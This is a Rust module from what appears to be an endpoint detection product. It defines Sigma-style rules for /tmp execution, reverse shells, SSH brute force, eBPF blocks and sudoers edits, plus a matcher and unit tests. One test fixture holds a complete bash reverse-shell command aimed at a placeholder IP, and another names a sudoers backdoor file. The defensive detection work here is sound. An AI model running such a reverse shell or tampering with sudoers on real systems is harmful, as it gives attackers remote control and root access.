use crate::telemetry::{
    AlertStatus, DetectionRule, Severity, SiemCategory, SiemTelemetryEvent, XdrAlertRecord,
};
use alloc::format;
use alloc::string::ToString;
use alloc::vec;
use alloc::vec::Vec;

macro_rules! detection_rule {
    (
        id: $id:expr,
        name: $name:expr,
        description: $desc:expr,
        mitre: $mitre:expr,
        engine: $engine:expr,
        severity: $sev:expr,
        category: $cat:expr
        $(, path_contains: $path:expr)?
        $(, action_equals: $action:expr)?
        $(, summary_contains: $summary:expr)?
    ) => {{
        #[allow(unused_mut)]
        let mut r = DetectionRule {
            id: $id.to_string(),
            name: $name.to_string(),
            description: $desc.to_string(),
            mitre: $mitre.to_string(),
            engine: $engine.to_string(),
            severity: $sev,
            category: Some($cat),
            path_contains: None,
            action_equals: None,
            summary_contains: None,
            enabled: true,
        };
        $(r.path_contains = Some($path.to_string());)?
        $(r.action_equals = Some($action.to_string());)?
        $(r.summary_contains = Some($summary.to_string());)?
        r
    }};
}

macro_rules! sigma_rules {
    ( $( { $($field:tt)* } ),* $(,)? ) => {
        vec![ $( detection_rule! { $($field)* } ),* ]
    };
}

pub fn default_detection_rules() -> Vec<DetectionRule> {
    sigma_rules![
        {
            id: "THOR-001",
            name: "Unsigned / Untrusted Binary Execution in /tmp",
            description: "Detects or blocks execution of binaries from /tmp or /dev/shm",
            mitre: "T1059.004",
            engine: "eBPF LSM",
            severity: Severity::Critical,
            category: SiemCategory::EbpfBlock,
            path_contains: "/tmp/"
        },
        {
            id: "THOR-002",
            name: "Reverse Shell / Interactive Socket Spawn",
            description: "Flags suspicious outbound shell or netcat/curl pipe activity",
            mitre: "T1059",
            engine: "Behavioral",
            severity: Severity::High,
            category: SiemCategory::Process,
            summary_contains: "/dev/tcp"
        },
        {
            id: "THOR-003",
            name: "SSH Authentication Failure Spike",
            description: "Detects failed SSH authentication attempts",
            mitre: "T1110",
            engine: "SIEM Window",
            severity: Severity::Medium,
            category: SiemCategory::Auth,
            action_equals: "auth_failed"
        },
        {
            id: "THOR-004",
            name: "eBPF LSM Mandatory Execution Denial (-EPERM)",
            description: "Any binary blocked by kernel LSM policy",
            mitre: "T1204",
            engine: "eBPF LSM",
            severity: Severity::Critical,
            category: SiemCategory::EbpfBlock
        },
        {
            id: "THOR-005",
            name: "Sensitive Credential / Sudoers File Modification",
            description: "Detects writes to /etc/sudoers or /etc/shadow",
            mitre: "T1548.003",
            engine: "File Integrity",
            severity: Severity::High,
            category: SiemCategory::File,
            path_contains: "/etc/sudoers"
        },
    ]
}

/// Evaluates a single `SiemTelemetryEvent` against active `DetectionRule`s
/// and returns any matching `XdrAlertRecord`s.
pub fn evaluate_event(
    event: &SiemTelemetryEvent,
    rules: &[DetectionRule],
    source_ip: &str,
) -> Vec<XdrAlertRecord> {
    let mut alerts = Vec::new();
    for rule in rules {
        if !rule.enabled {
            continue;
        }
        if let Some(cat) = rule.category {
            if event.category != cat {
                continue;
            }
        }
        if let Some(ref needle) = rule.path_contains {
            if !event.binary_path.contains(needle.as_str()) {
                continue;
            }
        }
        if let Some(ref action) = rule.action_equals {
            if event.action != *action {
                continue;
            }
        }
        if let Some(ref sum) = rule.summary_contains {
            if !event.summary.contains(sum.as_str()) {
                continue;
            }
        }

        alerts.push(XdrAlertRecord {
            id: format!("ALT-{}-{}", rule.id, event.id),
            rule_id: rule.id.clone(),
            timestamp_unix: event.timestamp_unix,
            title: rule.name.clone(),
            mitre: rule.mitre.clone(),
            hostname: event.hostname.clone(),
            source_ip: source_ip.to_string(),
            binary_sha256: event.binary_sha256.clone(),
            binary_path: event.binary_path.clone(),
            pid: event.pid,
            severity: rule.severity,
            action: event.action.clone(),
            zk_status: "Pending".to_string(),
            status: AlertStatus::Open,
        });
    }
    alerts
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sample_event() -> SiemTelemetryEvent {
        SiemTelemetryEvent {
            id: "ev-1".to_string(),
            timestamp_unix: 1700000000,
            hostname: "thorium-test-alma10".to_string(),
            category: SiemCategory::EbpfBlock,
            severity: Severity::Critical,
            action: "exec_blocked".to_string(),
            actor: "root".to_string(),
            binary_path: "/tmp/dropper".to_string(),
            binary_sha256: "abcd".to_string(),
            pid: 100,
            ppid: 1,
            summary: "blocked".to_string(),
            raw_json: "{}".to_string(),
        }
    }

    #[test]
    fn disabled_rule_never_fires() {
        let mut rules = default_detection_rules();
        for r in &mut rules {
            r.enabled = false;
        }
        let alerts = evaluate_event(&sample_event(), &rules, "10.0.0.1");
        assert!(alerts.is_empty());
    }

    #[test]
    fn partial_predicate_match_does_not_fire() {
        let rule = DetectionRule {
            id: "CUSTOM-1".to_string(),
            name: "Exact match".to_string(),
            description: "desc".to_string(),
            mitre: "T1059".to_string(),
            engine: "eBPF".to_string(),
            severity: Severity::High,
            category: Some(SiemCategory::EbpfBlock),
            path_contains: Some("/tmp/".to_string()),
            action_equals: Some("other_action".to_string()),
            summary_contains: None,
            enabled: true,
        };
        let alerts = evaluate_event(&sample_event(), &[rule], "10.0.0.1");
        assert!(alerts.is_empty());
    }

    #[test]
    fn default_rules_detect_reverse_shell_ssh_and_sudoers() {
        let rules = default_detection_rules();
        let mut ev = sample_event();

        ev.category = SiemCategory::Process;
        ev.summary = "bash -i >& /dev/tcp/198.51.100.1/4444".into();
        let a2 = evaluate_event(&ev, &rules, "10.0.0.1");
        assert!(a2.iter().any(|a| a.rule_id == "THOR-002"));

        ev.category = SiemCategory::Auth;
        ev.action = "auth_failed".into();
        let a3 = evaluate_event(&ev, &rules, "10.0.0.1");
        assert!(a3.iter().any(|a| a.rule_id == "THOR-003"));

        ev.category = SiemCategory::File;
        ev.binary_path = "/etc/sudoers.d/backdoor".into();
        let a5 = evaluate_event(&ev, &rules, "10.0.0.1");
        assert!(a5.iter().any(|a| a.rule_id == "THOR-005"));
    }
}

